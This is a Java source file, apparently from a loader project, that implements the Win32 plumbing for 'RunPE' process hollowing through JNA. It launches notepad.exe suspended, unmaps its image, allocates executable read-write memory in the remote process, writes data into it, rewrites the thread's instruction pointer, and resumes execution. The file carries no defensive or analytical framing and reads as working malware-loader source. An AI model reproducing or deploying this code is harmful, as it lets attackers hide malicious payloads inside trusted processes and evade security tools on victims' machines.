package dev.jbootstrap.payload.mem;

import com.sun.jna.Memory;
import com.sun.jna.Native;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.BaseTSD.SIZE_T;
import com.sun.jna.platform.win32.Kernel32;
import com.sun.jna.platform.win32.WinBase;
import com.sun.jna.platform.win32.WinDef.DWORD;
import com.sun.jna.platform.win32.WinDef.HMODULE;
import com.sun.jna.platform.win32.WinNT;
import com.sun.jna.platform.win32.WinNT.HANDLE;
import com.sun.jna.ptr.IntByReference;
import com.sun.jna.win32.StdCallLibrary;
import com.sun.jna.win32.W32APIOptions;

/** Win32 process memory APIs for RunPE (JNA). */
final class WinProcessMemory {

    static final int CREATE_SUSPENDED = 0x00000004;
    static final int CREATE_NEW_CONSOLE = 0x00000010;
    static final int MEM_COMMIT = 0x1000;
    static final int MEM_RESERVE = 0x2000;
    static final int PAGE_EXECUTE_READWRITE = 0x40;
    static final int CONTEXT_AMD64 = 0x00100000;
    static final int CONTEXT_CONTROL = CONTEXT_AMD64 | 0x00000001;
    static final int CONTEXT_INTEGER = CONTEXT_AMD64 | 0x00000002;
    static final int CONTEXT_FULL = CONTEXT_CONTROL | CONTEXT_INTEGER | (CONTEXT_AMD64 | 0x00000008);
    static final int CONTEXT64_SIZE = 0x4D0;
    /** Offsets inside AMD64 CONTEXT. */
    static final int CTX_FLAGS = 0x30;
    static final int CTX_RDX = 0x88;
    static final int CTX_RIP = 0xF8;
    static final int WAIT_TIMEOUT = 0x00000102;

    private WinProcessMemory() {}

    interface Ntdll extends StdCallLibrary {
        Ntdll INSTANCE = Native.load("ntdll", Ntdll.class, W32APIOptions.DEFAULT_OPTIONS);

        int NtUnmapViewOfSection(HANDLE processHandle, Pointer baseAddress);
    }

    /**
     * ASCII_OPTIONS required: GetProcAddress is always ANSI; LoadLibraryA must receive char*,
     * not wchar_t. DEFAULT_OPTIONS (Unicode) caused err=126 even for kernel32.dll.
     */
    interface Kernel32Extra extends StdCallLibrary {
        Kernel32Extra INSTANCE = Native.load("kernel32", Kernel32Extra.class, W32APIOptions.ASCII_OPTIONS);

        boolean GetThreadContext(HANDLE hThread, Pointer lpContext);

        boolean SetThreadContext(HANDLE hThread, Pointer lpContext);

        int ResumeThread(HANDLE hThread);

        /** Maps to LoadLibraryA with ASCII_OPTIONS. */
        HMODULE LoadLibrary(String name);

        Pointer GetProcAddress(HMODULE hModule, String name);

        Pointer GetProcAddress(HMODULE hModule, Pointer ordinal);

        boolean TerminateProcess(HANDLE hProcess, int uExitCode);

        int WaitForSingleObject(HANDLE hHandle, int dwMilliseconds);

        boolean GetExitCodeProcess(HANDLE hProcess, IntByReference lpExitCode);

        WinNT.HANDLE CreateRemoteThread(
                HANDLE hProcess,
                WinBase.SECURITY_ATTRIBUTES lpThreadAttributes,
                int dwStackSize,
                Pointer lpStartAddress,
                Pointer lpParameter,
                int dwCreationFlags,
                IntByReference lpThreadId);
    }

    static boolean isHost64() {
        String arch = System.getProperty("os.arch", "").toLowerCase();
        return arch.contains("64") || arch.equals("amd64");
    }

    static String hollowHostPath() {
        String root = System.getenv("SystemRoot");
        if (root == null || root.isBlank()) {
            root = "C:\\Windows";
        }
        return root + "\\System32\\notepad.exe";
    }

    static WinBase.PROCESS_INFORMATION createSuspended(String hostPath, boolean gui) throws PeLoadException {
        WinBase.STARTUPINFO si = new WinBase.STARTUPINFO();
        si.cb = new DWORD(si.size());
        WinBase.PROCESS_INFORMATION pi = new WinBase.PROCESS_INFORMATION();
        int flags = CREATE_SUSPENDED | (gui ? 0 : CREATE_NEW_CONSOLE);
        boolean ok = Kernel32.INSTANCE.CreateProcess(
                hostPath,
                hostPath,
                null,
                null,
                false,
                new DWORD(flags),
                null,
                null,
                si,
                pi);
        if (!ok) {
            throw new PeLoadException("CreateProcess failed: " + Kernel32.INSTANCE.GetLastError());
        }
        return pi;
    }

    static void closeProcessHandles(WinBase.PROCESS_INFORMATION pi) {
        if (pi.hThread != null) {
            Kernel32.INSTANCE.CloseHandle(pi.hThread);
        }
        if (pi.hProcess != null) {
            Kernel32.INSTANCE.CloseHandle(pi.hProcess);
        }
    }

    static void kill(WinBase.PROCESS_INFORMATION pi) {
        if (pi != null && pi.hProcess != null) {
            Kernel32Extra.INSTANCE.TerminateProcess(pi.hProcess, 1);
        }
    }

    static Pointer virtualAllocEx(HANDLE process, long address, int size) throws PeLoadException {
        Pointer base = address == 0 ? null : Pointer.createConstant(address);
        Pointer out = Kernel32.INSTANCE.VirtualAllocEx(
                process,
                base,
                new SIZE_T(size),
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE);
        if (out == null) {
            throw new PeLoadException("VirtualAllocEx failed: " + Kernel32.INSTANCE.GetLastError());
        }
        return out;
    }

    /** Write without duplicating the whole buffer in native Memory. */
    static void writeProcess(HANDLE process, long remoteAddr, byte[] data, int offset, int length)
            throws PeLoadException {
        final int chunk = 64 * 1024;
        Memory mem = new Memory(chunk);
        IntByReference written = new IntByReference();
        int done = 0;
        while (done < length) {
            int n = Math.min(chunk, length - done);
            mem.write(0, data, offset + done, n);
            if (!Kernel32.INSTANCE.WriteProcessMemory(
                    process,
                    Pointer.createConstant(remoteAddr + done),
                    mem,
                    n,
                    written)) {
                throw new PeLoadException("WriteProcessMemory failed @" + done + ": " + Kernel32.INSTANCE.GetLastError());
            }
            done += n;
        }
    }

    static long readRemoteU64(HANDLE process, long address) throws PeLoadException {
        Memory mem = new Memory(8);
        IntByReference read = new IntByReference();
        if (!Kernel32.INSTANCE.ReadProcessMemory(
                process,
                Pointer.createConstant(address),
                mem,
                8,
                read)) {
            throw new PeLoadException("ReadProcessMemory failed @" + Long.toHexString(address)
                    + ": " + Kernel32.INSTANCE.GetLastError());
        }
        return mem.getLong(0);
    }

    static void writeRemoteU64(HANDLE process, long address, long value) throws PeLoadException {
        Memory mem = new Memory(8);
        mem.setLong(0, value);
        IntByReference written = new IntByReference();
        if (!Kernel32.INSTANCE.WriteProcessMemory(
                process,
                Pointer.createConstant(address),
                mem,
                8,
                written)) {
            throw new PeLoadException("WriteProcessMemory(u64) failed: " + Kernel32.INSTANCE.GetLastError());
        }
    }

    /** GetThreadContext into raw 0x4D0 buffer (avoids fragile JNA Structure layout). */
    static Memory getThreadContext(HANDLE thread) throws PeLoadException {
        Memory ctx = new Memory(CONTEXT64_SIZE);
        ctx.clear();
        ctx.setInt(CTX_FLAGS, CONTEXT_FULL);
        if (!Kernel32Extra.INSTANCE.GetThreadContext(thread, ctx)) {
            throw new PeLoadException("GetThreadContext failed: " + Kernel32.INSTANCE.GetLastError());
        }
        return ctx;
    }

    static void setThreadContext(HANDLE thread, Memory ctx) throws PeLoadException {
        ctx.setInt(CTX_FLAGS, CONTEXT_FULL);
        if (!Kernel32Extra.INSTANCE.SetThreadContext(thread, ctx)) {
            throw new PeLoadException("SetThreadContext failed: " + Kernel32.INSTANCE.GetLastError());
        }
    }

    static void resume(HANDLE thread) throws PeLoadException {
        if (Kernel32Extra.INSTANCE.ResumeThread(thread) == -1) {
            throw new PeLoadException("ResumeThread failed: " + Kernel32.INSTANCE.GetLastError());
        }
    }

    static boolean stillAlive(HANDLE process, int waitMs) {
        int r = Kernel32Extra.INSTANCE.WaitForSingleObject(process, waitMs);
        return r == WAIT_TIMEOUT;
    }

    static Integer exitCode(HANDLE process) {
        IntByReference code = new IntByReference();
        if (Kernel32Extra.INSTANCE.GetExitCodeProcess(process, code)) {
            return code.getValue();
        }
        return null;
    }
}
